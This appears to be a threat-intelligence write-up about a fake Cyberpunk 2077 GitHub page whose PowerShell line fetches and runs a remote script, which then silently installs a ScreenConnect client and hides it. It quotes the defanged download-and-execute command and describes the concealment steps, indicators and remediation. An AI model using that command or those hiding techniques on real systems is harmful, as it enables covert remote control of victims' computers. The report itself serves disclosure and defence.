# Fake Cyberpunk 2077 Installer on GitHub Deploys Hidden ScreenConnect Client for Unattended Remote Access

Category: infrastructure-setup-patterns  
Published: 2026-12-11  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/github-game-lure-hidden-screenconnect

This GitHub page offered a free copy of Cyberpunk 2077, but the PowerShell line it gives leads to no game. The scripts behind it are written to install a ScreenConnect client without showing it and to hide it from the list of installed programs, and the installer is preset to call a server that has nothing to do with the game.

ScreenConnect is a legitimate product that support teams use to reach computers from a distance, and nothing we found suggests that its maker, ConnectWise, did anything wrong. Set up like this, it lets whoever runs that server watch and control the computer whenever it is switched on and online, even when nobody is sitting at it.

## What the reader sees

![GitHub repository page offering Cyberpunk 2077 with a Quick Install box that tells the reader to paste a command into PowerShell as administrator](images/65c4ffbd7a84.png)

*Screenshot\, 2026\-12\-11\. The GitHub page as a reader saw it\. The grey box covers an account name\. The host in the command is shown as it stood on the page\.*

The page looks like a game download, with the title, the cover picture and a list of system requirements further down. Near the top sits a box headed "Quick Install (PowerShell)" that tells the reader to open PowerShell as administrator and paste this command.

```
"game";iex (irm cmcfd[.]stream?t=setup)
```

The line fetches a script and runs it on the spot, and the reader never sees its contents. The same box says the game will start from the desktop afterwards, yet there it names Animal Crossing New Horizons, so the text was probably reused from another page. A second GitHub page, under the name of a Pokémon game, pointed at the same host and was already gone when we looked.

## How the attack works

We ran the first script once in our sandbox, which logs any attempt to start another program and does not carry it out. It downloads a much longer second script from the same host and tries to start it. We read the second script without running it. When it runs without administrator rights, it copies itself to a temporary folder and starts again, asking for those rights after every refusal.

The second script downloads an installer from a different host, `sc[.]cmcfd[.]us`, and runs it silently with the `/qn` option.

![Terminal output of six lines between 3166 and 3231 of the second script](images/b9999249510d.png)

*Screenshot\. The second script\: the installer\'s address\, where it is saved and the options for a silent installation\. Selected lines\, address defanged\.*

Once its own client is installed, the script looks for other ScreenConnect clients on the computer, stops them and uninstalls them. It recognises its own client by a fixed code, so a company's own support client would be removed along with any other client.

![Terminal output of eight lines between 2622 and 2634 of the second script](images/c7b455829640.png)

*Screenshot\. The second script\: clients other than its own are collected for removal\. Selected lines\.*

The script then sets a registry value on its client's entry that keeps it out of the list of installed programs.

![Terminal output of six lines between 2910 and 2927 of the second script](images/d688a7ca65d4.png)

*Screenshot\. The second script\: the registry value that hides its own client from the list of installed programs\. Selected lines\.*

The second script leaves antivirus and firewall settings alone, and the client's own service is the only way it starts with Windows.

## What gets installed

We unpacked the installer on an analysis machine and did not run it.

Inside is a ScreenConnect client, version 25.2.4.9229. The main programs and two of the libraries carry ConnectWise signatures that were valid when the files were signed, while the other libraries and the setup helpers carry no such signature. We saw no sign that the program code had been changed. The installer file that wraps them is unsigned, so those signatures say nothing about who chose its settings. We did not check whether the signing certificates were revoked later or compare the files with a copy from ConnectWise.

![Terminal output showing a signing certificate of Connectwise\, LLC issued by DigiCert](images/bc89503e73f1.png)

*Screenshot\. The signer of a program inside the installer\, and who issued the certificate\.*

The client is preset to connect to `relay[.]cmcfd[.]us` on port 8041 and to accept connections when nobody is present.

![Terminal output of the launch parameters in the installer](images/e8621356cb20.png)

*Screenshot\. The installer\'s settings\: the server the client calls and the port\. Address defanged\, key left out\.*

It runs as a Windows service that starts automatically, restarts after its first two failures and also loads in Safe Mode with Networking.

![Terminal output of the service name and start type in the installer](images/bd13672d8446.png)

*Screenshot\. The installer\'s service entry\: start type 2 means automatic start\.*

The settings that would show a remote session are switched off, among them the icon near the clock, the messages shown when someone connects and the banner telling the user that the computer is being controlled. In the program's own defaults these are on unless someone turns them off.

![Terminal output of fifteen client settings that are all false](images/252e98a38942.png)

*Screenshot\. The client\'s settings\: icon\, messages and banner are switched off\.*

The installer also includes the standard parts that let ScreenConnect work at the Windows sign-in screen, and we saw nothing showing that they are used here to capture passwords.

## Infrastructure

On 2026-12-11 the three host names used in this attack, `cmcfd[.]stream`, `sc[.]cmcfd[.]us` and `relay[.]cmcfd[.]us`, resolved to the same address, `185.161.209[.]195`. Both domains, `cmcfd[.]stream` and `cmcfd[.]us`, were registered together through Cloudflare's registrar on 2026-12-01 and use the same two Cloudflare name servers. That suggests they were bought in one order, although the records do not show by whom.

The indicator list also holds a second group of hosts, which belongs to a different PowerShell script and not to the ScreenConnect installer. On 2026-12-11 `cmcfd[.]cfd`, which has nearly the same name as the delivery host, served that script to us. We ran it in part in our sandbox and read the rest. It is written to download a password-protected archive and start the program inside. From the parts of that program we read, without running it, we judge it to be a loader that takes orders from a server. We did not contact the main server named in it, `moooooooooooops[.]cv`.

Six more hosts, `gitrm[.]sbs`, `gitview[.]sbs`, `viewgit[.]sbs`, `gitsl[.]xyz`, `kernelscv[.]cfd` and `nkrnl[.]cfd`, appear in public urlscan.io scans between 2026-10-18 and 2026-11-30, serving an archive at `/assets/2.zip` from `2.26.150[.]12`, the address that `cmcfd[.]cfd` also used. We did not analyse their archives, and our own requests on 2026-12-12 got no file.

Two next-stage hosts of the same group, `shcmd[.]cfd` and `csrwin[.]cfd`, used that address too. On 2026-12-21 our sandbox ran the first script of `shcmd[.]cfd`, which is 675 bytes long and has the SHA-256 `80404bc84994f772361ae12cc6344491080e43e3a89d5185d19174b808df81c1`. It fetches a second script from the same host, and our page on the [encrypted PowerShell kit](../encrypted-powershell-kit/) describes what that script does.

The hosts on `2.26.150[.]12` were registered through Global Domain Group LLC. `gitrm[.]sbs`, `gitview[.]sbs`, `viewgit[.]sbs` and `gitsl[.]xyz` date from 2026-09-11, `csrwin[.]cfd` from 2026-10-21, `kernelscv[.]cfd` from 2026-10-23, `nkrnl[.]cfd` from 2026-11-18, and `cmcfd[.]cfd` and `shcmd[.]cfd` from 2026-11-30. The server name `moooooooooooops[.]cv` was registered on 2026-11-22.

Nothing we found shows that the two groups are run by the same people.

### Reach

We found no figure for how many people opened the page or ran the command. We checked the repository's public counters on GitHub on 2026-12-17 and verified that it had no stars, forks or watchers. GitHub shows page views only to people with write access to a repository, so the counters say nothing about how many people saw it.

## Behavioural indicators

These come from reading the ScreenConnect scripts and the installer, and the second group of hosts is not covered. None of them was observed on a running Windows computer.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A downloaded script run from an administrator PowerShell window | PowerShell script-block logging, where it is switched on | `iex (irm cmcfd[.]stream?t=setup)`, or the same pattern with another host |
| The script restarting itself to gain administrator rights | Process start records, `C:\Windows\Temp` | Only when started without those rights: a copy at `C:\Windows\Temp\CWInstall_*\Installer.ps1` started again with `-ExecutionPolicy Bypass` in a hidden window after each refusal |
| Silent installation of a downloaded installer | Process start records, `C:\Windows\Temp` | `msiexec` with `/qn`, installer fetched from `sc[.]cmcfd[.]us`, log files whose names start with `cw_silent_` and `cw_msi_` |
| Other ScreenConnect clients removed | Services list, the temporary folder of the user who ran it | Happens only after its own client is installed and spares ScreenConnect servers; logs `uninstall-others.log` and `uninstall-others-*.msi.log` |
| Client hidden from installed programs | Registry, the client's uninstall entry | `SystemComponent` set to 1 |
| New remote-control service | Windows services | `ScreenConnect Client (85bd2f1a18c85ac2)`, automatic start, also runs in Safe Mode with Networking |
| Outbound remote-control connection | Firewall and DNS logs | `relay[.]cmcfd[.]us`, port 8041, as written in the installer settings; the name resolved to `185.161.209[.]195` on 2026-12-11 |

## What to do

**If you ran the command**

- Take the computer off the network, and assume that someone could see the screen, use the keyboard and copy files from the moment the command ran.
- From a different device that you trust, change the passwords you used or saved on that computer, starting with e-mail and banking, and sign out every other session. Change your Windows password as well.
- Reinstalling Windows is safer than removing ScreenConnect alone, because whoever had access could have installed more.

**For defenders**

- Search for the service `ScreenConnect Client (85bd2f1a18c85ac2)` and for connections to `cmcfd[.]stream`, `sc[.]cmcfd[.]us`, `relay[.]cmcfd[.]us` and `185.161.209[.]195`, and do not rely on the list of installed programs, where the client is hidden. Finding nothing does not prove that a computer is clean.
- A connection to one of the other hosts in the indicator list points to the second script described under Infrastructure and not to ScreenConnect.
- Keep the `cw_silent_` and `cw_msi_` log files in `C:\Windows\Temp` before a computer is rebuilt, since they show that the script ran and which steps it reached.
- Where ScreenConnect is used for your own support, compare the client code in the service name with your own, and check that your own client is still installed after an incident like this.
- Treat a page that asks people to paste a command into PowerShell to get a game as a warning sign, and tell users the same.

## How this was found

We found this page on 2026-12-11 and read its scripts and installer ourselves. Both the account's page and the repository date from 2026-12-05.

## Limits

We downloaded the ScreenConnect scripts and the installer from `cmcfd[.]stream` and `sc[.]cmcfd[.]us` and did not contact the remote-control service on `relay[.]cmcfd[.]us`, port 8041. For the second group we read the scripts and part of the program they start, and we did not analyse the archives of the six other hosts or of `shcmd[.]cfd`. We cannot say who runs these hosts, what they did on any computer that ran the command or how many people ran it.

## Reading the indicators

- Each host is listed by its role. In the ScreenConnect attack, the delivery host is named in the README command, the installer download host in the second script and the remote-access server in the installer's settings.
- The other hosts belong to the second group described under Infrastructure. Where their rows say first-stage script or next stage, they mean the scripts and archives described there.
- The address `2.26.150[.]12` has a row of its own because a public scan of it holds the same page as hosts in that group.
- Four of the listed files come from the ScreenConnect attack. They are the first script, the second script both as downloaded and as written to disk in the sandbox, and the installer. On a real Windows computer the hash of the script on disk may differ.
- The file whose hash begins with `80404bc8` is the first script of `shcmd[.]cfd`, a host of the second group.
- The installer had the same hash in both of our downloads, but the server may build a new one for each download, so a different hash does not rule it out.

## Indicators

15 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| next-stage archive host | 6 |
| next-stage host | 3 |
| command-and-control host | 1 |
| delivery host | 1 |
| host with the same page | 1 |
| installer download host | 1 |
| lure repository | 1 |
| remote-access server | 1 |

## Files

| SHA-256 |
| --- |
| `80272404eb60b1e7f3f91b1590f86f73016d5295dead097181754eae6b46821c` |
| `b0bfdd4e4152c5a8ff46263e4fe3ef81bf4b1365471693fb53050e2d80e231c7` |
| `a2a8d42b3f18418c394af1e777bc346d324841b0b6daa5580085877a49ce5ab2` |
| `fe316d6dc918504afa5062c08a32dfd91a0518b3ef4b5d90d3f028810858addd` |
